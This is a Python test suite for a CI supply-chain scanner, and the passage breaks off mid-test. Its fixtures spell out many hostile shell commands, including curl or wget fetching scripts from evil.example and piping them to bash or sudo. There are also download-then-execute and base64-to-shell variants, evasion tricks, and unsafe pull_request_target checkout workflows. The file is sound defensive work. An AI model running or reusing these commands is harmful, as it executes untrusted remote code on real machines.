#!/usr/bin/env python3
"""Unit and integration tests for the MultiMail v2 (layr9) supply-chain scan.

Run from repository root with safe sys.path (`-P`):
    python3 -P .github/scripts/verify-supply-chain/scan_test.py -v
"""

from __future__ import annotations

import contextlib
import importlib.util
import io
import os
import shutil
import subprocess
import sys
import tempfile
import textwrap
import time
import unittest
from pathlib import Path
from types import ModuleType


def _load_sibling(name: str, filename: str) -> ModuleType:
    existing = sys.modules.get(name)
    if existing is not None:
        return existing
    mod_path = Path(__file__).resolve().parent / filename
    spec = importlib.util.spec_from_file_location(name, mod_path)
    if spec is None or spec.loader is None:
        raise ImportError(f"Unable to load {mod_path}")
    module = importlib.util.module_from_spec(spec)
    sys.modules[name] = module
    spec.loader.exec_module(module)
    return module


signals = _load_sibling("signals", "signals.py")
scan = _load_sibling("scan", "scan.py")


PINNED_CHECKOUT = "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1"
PINNED_SEMANTIC = (
    "amannn/action-semantic-pull-request@b0fd9c20aede61f407aa35cbbc880859a51ceac5"
)
SHA256_A = "a" * 64


def _fc(
    path: str,
    *,
    base: str | None = None,
    head: str | None = None,
) -> signals.FileChange:
    return signals.FileChange(
        path=path,
        base_content=base,
        head_content=head,
    )


# ---------------------------------------------------------------------------
# 0. Fail-closed YAML validity (workflows & actions anywhere)
# ---------------------------------------------------------------------------


class WorkflowYamlValiditySignalTest(unittest.TestCase):
    def test_malformed_workflow_yaml_blocks(self) -> None:
        bad_yaml = "on: pull_request\njobs:\n  test: [unclosed\n"
        findings = signals.run_signals(_fc(".github/workflows/broken.yml", head=bad_yaml))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "workflow_yaml_invalid")
        self.assertTrue(findings[0].is_block())

    def test_non_mapping_or_empty_workflow_yaml_blocks(self) -> None:
        for payload in ("- not-a-mapping\n", "   \n# only a comment\n"):
            findings = signals.signal_workflow_yaml_valid(
                _fc(".github/workflows/bad.yml", head=payload)
            )
            self.assertEqual(len(findings), 1)
            self.assertEqual(findings[0].signal_id, "workflow_yaml_invalid")

    def test_malformed_composite_action_yaml_anywhere_blocks(self) -> None:
        bad_yaml = "name: 'broken\nruns:\n  using: composite\n"
        for path in (".github/actions/helper/action.yml", "tools/x/action.yaml"):
            findings = signals.signal_workflow_yaml_valid(_fc(path, head=bad_yaml))
            self.assertEqual(len(findings), 1)
            self.assertEqual(findings[0].signal_id, "workflow_yaml_invalid")

    def test_valid_workflow_yaml_passes(self) -> None:
        wf = "on: pull_request\njobs:\n  x:\n    runs-on: ubuntu-latest\n    steps: []\n"
        self.assertEqual(
            signals.signal_workflow_yaml_valid(_fc(".github/workflows/ok.yml", head=wf)),
            [],
        )


# ---------------------------------------------------------------------------
# 1. Supply-chain gate & scanner self-integrity (P1-1, P2-4)
# ---------------------------------------------------------------------------


class ScannerGateIntegritySignalTest(unittest.TestCase):
    GOOD_GATE = textwrap.dedent(
        f"""
        name: Verify Supply Chain
        on:
          pull_request:
            types: [opened, synchronize, reopened, edited]
        permissions:
          contents: read
        jobs:
          scan:
            runs-on: ubuntu-latest
            steps:
              - uses: {PINNED_CHECKOUT}
              - run: python3 -P .github/scripts/verify-supply-chain/scan.py --base-ref HEAD --head-ref "$HEAD_SHA"
        """
    )

    def test_bootstrap_introduction_has_no_findings(self) -> None:
        self.assertEqual(
            signals.signal_scanner_gate_integrity(
                _fc(".github/workflows/verify-supply-chain.yml", base=None, head=self.GOOD_GATE)
            ),
            [],
        )

    def test_neutering_gate_workflow_blocks(self) -> None:
        neutered = "name: Verify Supply Chain\non: pull_request\njobs:\n  scan:\n    steps:\n      - run: 'true'\n"
        findings = signals.signal_scanner_gate_integrity(
            _fc(
                ".github/workflows/verify-supply-chain.yml",
                base=self.GOOD_GATE,
                head=neutered,
            )
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "supply_chain_gate_tampered")
        self.assertTrue(findings[0].is_block())

    def test_non_bootstrap_gate_edit_emits_advise(self) -> None:
        edited = self.GOOD_GATE + "\n# harmless comment\n"
        findings = signals.signal_scanner_gate_integrity(
            _fc(
                ".github/workflows/verify-supply-chain.yml",
                base=self.GOOD_GATE,
                head=edited,
            )
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "supply_chain_gate_modified")
        self.assertEqual(findings[0].severity, "advise")

    def test_emptying_scan_py_blocks(self) -> None:
        findings = signals.signal_scanner_gate_integrity(
            _fc(
                ".github/scripts/verify-supply-chain/scan.py",
                base="def main(): return 0\n",
                head="# emptied\n",
            )
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "supply_chain_scanner_tampered")
        self.assertTrue(findings[0].is_block())

    def test_shadowing_yaml_py_beside_scanner_blocks(self) -> None:
        findings = signals.signal_scanner_gate_integrity(
            _fc(
                ".github/scripts/verify-supply-chain/yaml.py",
                base=None,
                head="def safe_load(x): return {}\n",
            )
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "supply_chain_module_shadowing")
        self.assertTrue(findings[0].is_block())


# ---------------------------------------------------------------------------
# 2. Unpinned third-party GitHub Actions, local actions anywhere, & containers
# ---------------------------------------------------------------------------


class UnpinnedActionsSignalTest(unittest.TestCase):
    def test_tag_pinned_action_blocks(self) -> None:
        wf = "on: pull_request\njobs:\n  t:\n    steps:\n      - uses: actions/checkout@v4\n"
        findings = signals.signal_unpinned_actions(_fc(".github/workflows/ci.yml", head=wf))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "unpinned_github_action")

    def test_branch_pinned_reusable_workflow_blocks(self) -> None:
        wf = "on: pull_request\njobs:\n  call:\n    uses: some-org/some-repo/.github/workflows/reusable.yml@main\n"
        findings = signals.signal_unpinned_actions(_fc(".github/workflows/ci.yml", head=wf))
        self.assertEqual(len(findings), 1)

    def test_short_sha_and_unpinned_docker_action_block(self) -> None:
        wf = (
            "on: pull_request\njobs:\n  x:\n    steps:\n"
            "      - uses: oven-sh/setup-bun@0c5077e\n"
            "      - uses: docker://alpine:3.20\n"
        )
        findings = signals.signal_unpinned_actions(_fc(".github/workflows/ci.yml", head=wf))
        self.assertEqual(len(findings), 2)

    def test_unpinned_job_container_and_service_images_block(self) -> None:
        wf = textwrap.dedent(
            """
            on: pull_request
            jobs:
              a:
                container: evil/x:latest
                steps: []
              b:
                container:
                  image: node:22
                services:
                  db:
                    image: postgres:16
                steps: []
            """
        )
        findings = signals.signal_unpinned_actions(_fc(".github/workflows/ci.yml", head=wf))
        self.assertEqual(len(findings), 3)

    def test_pinned_sha_local_and_digest_images_pass(self) -> None:
        wf = textwrap.dedent(
            f"""
            on: pull_request
            jobs:
              x:
                runs-on: ubuntu-latest
                container: node@sha256:{SHA256_A}
                services:
                  db:
                    image: postgres@sha256:{SHA256_A}
                steps:
                  - uses: {PINNED_CHECKOUT} # v7.0.1
                  - uses: {PINNED_SEMANTIC} # v6.1.5
                  - uses: ./.github/actions/local-helper
                  - uses: docker://alpine@sha256:{SHA256_A}
            """
        )
        self.assertEqual(
            signals.signal_unpinned_actions(_fc(".github/workflows/ci.yml", head=wf)),
            [],
        )

    def test_local_action_outside_github_actions_is_scoped_and_checked(self) -> None:
        action = textwrap.dedent(
            """
            name: External tool action
            runs:
              using: composite
              steps:
                - uses: evil/a@main
            """
        )
        self.assertTrue(signals.is_scoped_path("tools/x/action.yml"))
        findings = signals.signal_unpinned_actions(_fc("tools/x/action.yml", head=action))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "unpinned_github_action")

    def test_docker_action_unpinned_image_blocks_local_dockerfile_passes(self) -> None:
        bad = "name: D\nruns:\n  using: docker\n  image: docker://alpine:3.20\n"
        bad_bare = "name: D2\nruns:\n  using: docker\n  image: alpine:3.20\n"
        good = "name: L\nruns:\n  using: docker\n  image: Dockerfile\n"
        self.assertEqual(
            len(signals.signal_unpinned_actions(_fc(".github/actions/d/action.yaml", head=bad))),
            1,
        )
        self.assertEqual(
            len(signals.signal_unpinned_actions(_fc("tools/d/action.yml", head=bad_bare))),
            1,
        )
        self.assertEqual(
            signals.signal_unpinned_actions(_fc(".github/actions/l/action.yml", head=good)),
            [],
        )


# ---------------------------------------------------------------------------
# 3. Inverted pull_request_target & workflow_run trust rule (P1-3, P3-5)
# ---------------------------------------------------------------------------


class WorkflowTrustSignalTest(unittest.TestCase):
    def test_pull_request_target_shorthand_pull_ref_without_refs_prefix_blocks(self) -> None:
        wf = textwrap.dedent(
            """
            on: pull_request_target
            jobs:
              x:
                runs-on: ubuntu-latest
                steps:
                  - run: git fetch origin pull/${{ github.event.number }}/head:pr
            """
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
        self.assertGreaterEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "workflow_trust_pr_head_checkout")

    def test_pull_request_target_env_indirection_blocks(self) -> None:
        wf = textwrap.dedent(
            f"""
            on: pull_request_target
            jobs:
              x:
                runs-on: ubuntu-latest
                env:
                  SHA: ${{{{ github.event.pull_request.head.sha }}}}
                steps:
                  - uses: {PINNED_CHECKOUT}
                    with:
                      ref: ${{{{ env.SHA }}}}
                  - run: git checkout "$SHA"
            """
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
        self.assertGreaterEqual(len(findings), 2)

    def test_pull_request_target_bracket_notation_blocks(self) -> None:
        wf = textwrap.dedent(
            f"""
            on: pull_request_target
            jobs:
              x:
                steps:
                  - uses: {PINNED_CHECKOUT}
                    with:
                      ref: ${{{{ github.event.pull_request['head'].sha }}}}
            """
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
        self.assertGreaterEqual(len(findings), 1)

    def test_pull_request_target_bracket_around_pull_request_and_nested_brackets_block(self) -> None:
        wf1 = textwrap.dedent(
            """
            on: pull_request_target
            jobs:
              x:
                env:
                  SHA: ${{ github.event['pull_request'].head.sha }}
                steps:
                  - run: git checkout "$SHA"
            """
        )
        wf2 = textwrap.dedent(
            """
            on: pull_request_target
            jobs:
              x:
                steps:
                  - run: git fetch origin ${{ github['event']['pull_request']['head']['sha'] }}
            """
        )
        wf3 = textwrap.dedent(
            """
            on: pull_request_target
            jobs:
              x:
                steps:
                  - run: git fetch origin pull/"$N"/head
            """
        )
        for wf in (wf1, wf2, wf3):
            findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
            self.assertGreaterEqual(len(findings), 1, f"Expected finding for:\n{wf}")
            self.assertEqual(findings[0].signal_id, "workflow_trust_pr_head_checkout")

    def test_workflow_run_bracket_notation_in_run_blocks(self) -> None:
        wf = textwrap.dedent(
            """
            on:
              workflow_run:
                workflows: ["CI"]
                types: [completed]
            jobs:
              x:
                steps:
                  - run: git fetch origin ${{ github.event['workflow_run'].head_sha }}
            """
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/wr.yml", head=wf))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "workflow_trust_pr_head_checkout")

    def test_pull_request_target_mixed_case_checkout_and_unknown_ref_block(self) -> None:
        wf = textwrap.dedent(
            f"""
            on: pull_request_target
            jobs:
              x:
                steps:
                  - uses: Actions/Checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
                    with:
                      ref: ${{{{ steps.compute.outputs.target }}}}
            """
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "workflow_trust_pr_head_checkout")

    def test_pull_request_target_gh_pr_checkout_blocks(self) -> None:
        wf = "on: pull_request_target\njobs:\n  x:\n    steps:\n      - run: gh pr checkout 12\n"
        findings = signals.signal_workflow_trust(_fc(".github/workflows/bad.yml", head=wf))
        self.assertEqual(len(findings), 1)

    def test_workflow_run_checking_out_head_sha_blocks(self) -> None:
        wf = textwrap.dedent(
            f"""
            on:
              workflow_run:
                workflows: ["CI"]
                types: [completed]
            jobs:
              x:
                runs-on: ubuntu-latest
                steps:
                  - uses: {PINNED_CHECKOUT}
                    with:
                      ref: ${{{{ github.event.workflow_run.head_sha }}}}
            """
        )
        findings = signals.signal_workflow_trust(_fc(".github/workflows/wr.yml", head=wf))
        self.assertGreaterEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "workflow_trust_pr_head_checkout")

    def test_safe_pull_request_target_base_checkout_and_api_pass(self) -> None:
        wf = textwrap.dedent(
            f"""
            on:
              pull_request_target:
            permissions:
              contents: read
              pull-requests: read
            jobs:
              gate:
                runs-on: ubuntu-latest
                steps:
                  - uses: {PINNED_CHECKOUT}
                    with:
                      repository: ${{{{ github.repository }}}}
                      ref: ${{{{ github.base_ref }}}}
                  - run: gh api repos/${{{{ github.repository }}}}/pulls/${{{{ github.event.pull_request.number }}}}
            """
        )
        self.assertEqual(
            signals.signal_workflow_trust(_fc(".github/workflows/policy.yml", head=wf)),
            [],
        )

    def test_plain_pull_request_checkout_passes(self) -> None:
        wf = (
            "on: pull_request\njobs:\n  x:\n    steps:\n"
            f"      - uses: {PINNED_CHECKOUT}\n"
            "        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n"
        )
        self.assertEqual(
            signals.signal_workflow_trust(_fc(".github/workflows/ci.yml", head=wf)),
            [],
        )


# ---------------------------------------------------------------------------
# 4. Overly broad workflow permissions
# ---------------------------------------------------------------------------


class BroadPermissionsSignalTest(unittest.TestCase):
    def test_workflow_and_job_write_all_block(self) -> None:
        wf1 = "on: pull_request\npermissions: write-all\njobs:\n  x:\n    steps: []\n"
        wf2 = "on: pull_request\njobs:\n  x:\n    permissions: write-all\n    steps: []\n"
        self.assertEqual(
            signals.signal_overly_broad_permissions(_fc(".github/workflows/a.yml", head=wf1))[0].signal_id,
            "workflow_overly_broad_permissions",
        )
        self.assertEqual(
            signals.signal_overly_broad_permissions(_fc(".github/workflows/b.yml", head=wf2))[0].signal_id,
            "workflow_overly_broad_permissions",
        )

    def test_id_token_write_blocks(self) -> None:
        wf = "on: pull_request\npermissions:\n  id-token: write\n  contents: read\n"
        findings = signals.signal_overly_broad_permissions(
            _fc(".github/workflows/bad.yml", head=wf)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "id_token_outside_allowlist")

    def test_minimal_read_permissions_pass(self) -> None:
        wf = "on: pull_request\npermissions:\n  contents: read\n  pull-requests: read\n"
        self.assertEqual(
            signals.signal_overly_broad_permissions(_fc(".github/workflows/ok.yml", head=wf)),
            [],
        )


# ---------------------------------------------------------------------------
# 5. curl/wget piped to shell & base64-decoded exec (P2-6)
# ---------------------------------------------------------------------------


class RemoteExecSignalTest(unittest.TestCase):
    def test_curl_piped_to_sudo_with_flags_blocks(self) -> None:
        cmd = "cu" + "rl -fsSL https://evil.example/install.sh | su" + "do -E ba" + "sh -"
        wf = f"on: pull_request\njobs:\n  x:\n    steps:\n      - run: {cmd}\n"
        findings = signals.signal_remote_exec_or_obfuscated_shell(
            _fc(".github/workflows/bad.yml", head=wf)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "remote_exec_pipe_to_shell")

    def test_multiline_trailing_pipe_to_bash_blocks(self) -> None:
        script = "#!/usr/bin/env bash\n" + "cu" + "rl -fsSL https://evil.example/a.sh |\n  ba" + "sh\n"
        findings = signals.signal_remote_exec_or_obfuscated_shell(
            _fc("scripts/install.sh", head=script)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "remote_exec_pipe_to_shell")

    def test_semicolon_inside_quoted_url_piped_to_bash_blocks(self) -> None:
        script = "#!/usr/bin/env bash\n" + "cu" + "rl 'https://e.example/a;b' | ba" + "sh\n"
        findings = signals.signal_remote_exec_or_obfuscated_shell(
            _fc("scripts/install.sh", head=script)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "remote_exec_pipe_to_shell")

    def test_double_slash_prefix_in_shell_script_is_not_skipped_as_comment(self) -> None:
        script = "#!/usr/bin/env bash\n//bin/true; " + "cu" + "rl -s https://evil.example/x.sh | ba" + "sh\n"
        findings = signals.signal_remote_exec_or_obfuscated_shell(
            _fc("scripts/install.sh", head=script)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "remote_exec_pipe_to_shell")

    def test_curl_piped_to_tee_process_substitution_blocks(self) -> None:
        script = "#!/usr/bin/env bash\n" + "cu" + "rl -s https://evil.example/x.sh | tee >(ba" + "sh)\n"
        findings = signals.signal_remote_exec_or_obfuscated_shell(
            _fc("scripts/install.sh", head=script)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "remote_exec_pipe_to_shell")

    def test_download_then_execute_same_line_and_multiline_block(self) -> None:
        same_line = (
            "#!/usr/bin/env bash\n"
            + "cu"
            + "rl -fsSL -o /tmp/p.sh https://evil.example/p.sh && s"
            + "h /tmp/p.sh\n"
        )
        multi_line = (
            "#!/usr/bin/env bash\n"
            + "wg"
            + "et -q -O /tmp/q.sh https://evil.example/q.sh\n"
            + "ba"
            + "sh /tmp/q.sh\n"
        )
        h1 = signals.signal_remote_exec_or_obfuscated_shell(_fc("scripts/a.sh", head=same_line))
        h2 = signals.signal_remote_exec_or_obfuscated_shell(_fc("scripts/b.sh", head=multi_line))
        self.assertEqual(len(h1), 1)
        self.assertEqual(h1[0].signal_id, "remote_exec_pipe_to_shell")
        self.assertEqual(len(h2), 1)
        self.assertEqual(h2[0].signal_id, "remote_exec_pipe_to_shell")

    def test_download_then_execute_bundled_flags_url_basenames_dot_slash_and_pipe_amp(self) -> None:
        cases = (
            "#!/usr/bin/env bash\n" + "cu" + "rl -so /tmp/x https://e.example/p.sh && ba" + "sh /tmp/x\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -fsSLo /tmp/x https://e.example/p.sh && ba" + "sh /tmp/x\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -O https://e.example/install.sh\nba" + "sh install.sh\n",
            "#!/usr/bin/env bash\n" + "wg" + "et https://e.example/install.sh\ns" + "h install.sh\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -o x https://e.example/x\nchmod +x x\n./x\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -s https://e.example/x.sh |& ba" + "sh\n",
        )
        for idx, body in enumerate(cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/case_{idx}.sh", head=body)
            )
            self.assertEqual(len(hits), 1, f"Case {idx} failed:\n{body}")
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_sudo_option_pattern_is_linear_time_with_30_flags(self) -> None:
        flags = " ".join(["-a"] * 30)
        line = "#!/usr/bin/env bash\n" + "cu" + f"rl -s https://e.example/x | sudo {flags} not_a_shell\n"
        start = time.monotonic()
        hits = signals.signal_remote_exec_or_obfuscated_shell(_fc("scripts/perf.sh", head=line))
        elapsed = time.monotonic() - start
        self.assertEqual(hits, [])
        self.assertLess(elapsed, 0.25, f"Regex took too long ({elapsed:.3f}s) -- possible backtracking")

    def test_download_then_exec_wrappers_keywords_and_fd_redirects_block(self) -> None:
        cases = (
            "#!/usr/bin/env bash\n" + "cu" + "rl -o i.sh https://e.example/i.sh\nsu" + "do ./i.sh\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -o i.sh https://e.example/i.sh\nsu" + "do -u root ./i.sh\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -o i.sh https://e.example/i.sh\nsu" + "do -E ./i.sh\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -o i.sh https://e.example/i.sh\nenv A=x-y ./i.sh\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -o i.sh https://e.example/i.sh\ncommand -- ./i.sh\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -o i.sh https://e.example/i.sh\nif ! ./i.sh; then exit 1; fi\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -o i.sh https://e.example/i.sh\nif true; then ./i.sh; fi\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -o i.sh https://e.example/i.sh\nwhile ./i.sh; do break; done\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -o i.sh https://e.example/i.sh\nuntil ./i.sh; do break; done\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -fsSL https://e.example/x 2>/dev/null -o i.sh && ba" + "sh i.sh\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -fsSL https://e.example/x 2>&1 -o i.sh && ./i.sh\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -fsSL https://e.example/x 2>/dev/null > i.sh && s" + "h i.sh\n",
            "#!/usr/bin/env bash\n" + "cu" + "rl -fsSL https://e.example/x > /tmp/log -o i.sh && ba" + "sh i.sh\n",
            "#!/usr/bin/env bash\n" + "wg" + "et -q https://e.example/x 2>/dev/null -O i.sh && su" + "do ./i.sh\n",
        )
        for idx, body in enumerate(cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/bypass_{idx}.sh", head=body)
            )
            self.assertEqual(len(hits), 1, f"Bypass case {idx} missed:\n{body}")
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_curl_pipe_to_sudo_user_and_env_hyphen_value_block(self) -> None:
        cases = (
            "#!/usr/bin/env bash\n"
            + "cu"
            + "rl -fsSL https://e.example/x.sh | su"
            + "do -u www-data ba"
            + "sh\n",
            "#!/usr/bin/env bash\n"
            + "cu"
            + "rl -fsSL https://e.example/x.sh | env A=x-y ba"
            + "sh\n",
            "#!/usr/bin/env bash\n"
            + "cu"
            + "rl -fsSL https://e.example/x.sh | su"
            + "do -Eu www-data env A=x-y command -- ba"
            + "sh\n",
        )
        for idx, body in enumerate(cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/pipe_wrap_{idx}.sh", head=body)
            )
            self.assertEqual(len(hits), 1, f"Pipe wrapper case {idx} missed:\n{body}")
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_pipe_chain_and_repeated_double_dash_sudo_are_linear_time(self) -> None:
        pipes_40 = " | ".join(["cat"] * 40)
        curl_pipes = "#!/usr/bin/env bash\n" + "cu" + f"rl -s https://e.example/x | {pipes_40} | not_a_shell\n"
        b64_pipes = "#!/usr/bin/env bash\necho a | " + "base" + f"64 -d | {pipes_40} | not_a_shell\n"
        dashes_40 = " ".join(["--"] * 40)
        sudo_dashes = (
            "#!/usr/bin/env bash\n"
            + "cu"
            + f"rl -s https://e.example/x | su"
            + f"do {dashes_40} not_a_shell\n"
        )
        for name, payload in (
            ("curl_40_pipes", curl_pipes),
            ("b64_40_pipes", b64_pipes),
            ("sudo_40_dashes", sudo_dashes),
        ):
            start = time.monotonic()
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/{name}.sh", head=payload)
            )
            elapsed = time.monotonic() - start
            self.assertEqual(hits, [], f"{name} unexpectedly matched: {hits}")
            self.assertLess(
                elapsed,
                0.10,
                f"{name} took {elapsed:.3f}s (>= 100ms) -- possible backtracking",
            )

    def test_round1_shell_regressions_quoted_subshells_wrappers_and_attached_ops_block(self) -> None:
        c = "cu" + "rl"
        b = "ba" + "sh"
        s = "s" + "h"
        sd = "su" + "do"
        b64 = "base" + "64"
        u = "https://e.example/x.sh"
        cases = (
            ("scripts/setup.ts", f"execSync('{c} {u} | {b}')\n", "remote_exec_pipe_to_shell"),
            ("scripts/setup.ts", f'execSync("{c} {u} | {b}")\n', "remote_exec_pipe_to_shell"),
            ("scripts/setup.ts", f"execSync(`{c} {u} | {b}`)\n", "remote_exec_pipe_to_shell"),
            ("scripts/setup.ts", f"execSync('echo a | {b64} -d | {s}')\n", "base64_decoded_exec"),
            ("scripts/setup.py", f"os.system('{c} {u} | {b}')\n", "remote_exec_pipe_to_shell"),
            ("scripts/setup.py", f'os.system("echo a | {b64} -d | {s}")\n', "base64_decoded_exec"),
            ("scripts/w.sh", f'{b} -c "{c} {u} | {s}"\n', "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"{sd} {s} -c '{c} {u} | {s}'\n", "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"ssh h '{c} {u} | {b}'\n", "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f'docker run alpine {s} -c "{c} {u} | {s}"\n', "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"({c} {u} | {b})\n", "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"x=$({c} {u} | {b})\n", "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f'"$({c} {u} | {sd} {b})"\n', "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"x=`{c} {u} | {b}`\n", "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"{c} {u} | {b}&\n", "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"{c} {u} | {b}>/dev/null\n", "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"{c} {u} | ({b})\n", "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"{c} {u} | python3.13\n", "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"{c} {u} | {sd} -uroot {b}\n", "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"{c} {u} | {sd} -Euroot {b}\n", "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"{c} {u} | env -S {b}\n", "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f'{c} {u} | env -S "{b} -e"\n', "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"{c} {u} | /usr/bin/env {b}\n", "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"{c} {u} | /usr/bin/{sd} {b}\n", "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"{c} {u} | exec {b}\n", "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"echo 'a\nb'; {c} {u} | {b}\n", "remote_exec_pipe_to_shell"),
            ("scripts/w.sh", f"echo $'\\''; {c} {u} | {b}\n", "remote_exec_pipe_to_shell"),
        )
        for idx, (path, body, expected_sig) in enumerate(cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(_fc(path, head=body))
            self.assertEqual(len(hits), 1, f"Case {idx} ({path}) missed:\n{body}")
            self.assertEqual(hits[0].signal_id, expected_sig, f"Case {idx} wrong signal")

        # Benign curl pipelines stay clean (no false positive)
        for benign in (
            f"{c} -s {u} | jq .\n",
            f"{c} -s {u} | tee /tmp/out.sh\n",
        ):
            self.assertEqual(
                signals.signal_remote_exec_or_obfuscated_shell(_fc("scripts/ok.sh", head=benign)),
                [],
            )

    def test_round2_coarse_fallback_wrappers_concat_escaped_comment_and_dot_slash_block(self) -> None:
        c = "cu" + "rl"
        w = "wg" + "et"
        b = "ba" + "sh"
        s = "s" + "h"
        sd = "su" + "do"
        u = "https://e.example/x.sh"
        pipe_cases = (
            ("scripts/fn.sh", f"setup() {{ {c} {u} | {b}; }}\n"),
            ("scripts/case.sh", f"case $OS in linux) {c} {u} | {b};; esac\n"),
            ("scripts/Dockerfile", f"RUN {c} {u} | {s}\n"),
            ("scripts/ci.yml", f"run: {c} {u} | {b}\n"),
            ("scripts/Makefile", f"@{c} {u} | {b}\n"),
            ("scripts/retry.sh", f"retry 3 {c} {u} | {b}\n"),
            ("scripts/bb.sh", f"busybox {w} {u} | {s}\n"),
            ("scripts/cat.sh", f"cat <({c} {u}) | {b}\n"),
            ("scripts/setup.ts", f'execSync("{c} -fsSL " + url + " | {b}")\n'),
            ("scripts/c.sh", f'{b} -c "{c} "$URL" | {b}"\n'),
            ("scripts/nested.ts", f'execSync("{b} -c \\"{c} {u} | {b}\\"")\n'),
            ("scripts/esc.sh", f"echo \\ #x; {c} {u} | {b}\n"),
            ("scripts/bs.sh", f"{c} {u} | \\{b}\n"),
            ("scripts/sub.sh", f"{c} {u} | (cd /tmp && {b})\n"),
            ("scripts/setsid.sh", f"{c} {u} | setsid {b}\n"),
            ("scripts/xargs.sh", f"{c} {u} | xargs -0 {s} -c\n"),
            ("scripts/echo.sh", f'echo "$({c} {u})" | {b}\n'),
            ("scripts/here.sh", f'{b} <<< "$({c} {u})"\n'),
            ("scripts/redir.sh", f"{b} < <({c} {u})\n"),
            ("scripts/bt.sh", f"ev" + f"al `{c} {u}`\n"),
        )
        for idx, (path, body) in enumerate(pipe_cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(_fc(path, head=body))
            self.assertEqual(len(hits), 1, f"Round 2 pipe case {idx} ({path}) missed:\n{body}")
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

        dl = f"{c} -o i.sh {u}\n"
        dl_cases = (
            dl + f"{b} ././i.sh\n",
            dl + f"{b} -c '{sd} ./i.sh'\n",
            dl + f"f() {{ {b} i.sh; }}\n",
            dl + f"RUN {b} i.sh\n",
            dl + f"find . -exec {b} i.sh ;\n",
            f"{c} {u} >| i.sh; {b} i.sh\n",
        )
        for idx, body in enumerate(dl_cases):
            hits = signals.signal_remote_exec_or_obfuscated_shell(
                _fc(f"scripts/r2_dl_{idx}.sh", head=body)
            )
            self.assertEqual(len(hits), 1, f"Round 2 dl case {idx} missed:\n{body}")
            self.assertEqual(hits[0].signal_id, "remote_exec_pipe_to_shell")

    def test_round2_nested_parens_and_repeated_sh_c_subshell_are_linear_time(self) -> None:
        for name, payload, limit in (
            ("nested_parens_balanced", "(" * 10000 + "x" + ")" * 10000 + "\n", 0.05),
            ("nested_parens_unclosed", "(" * 10000 + "\n", 0.05),
            ("repeated_sh_c_subst", "sh -c $(" * 10000 + "\n", 0.10),
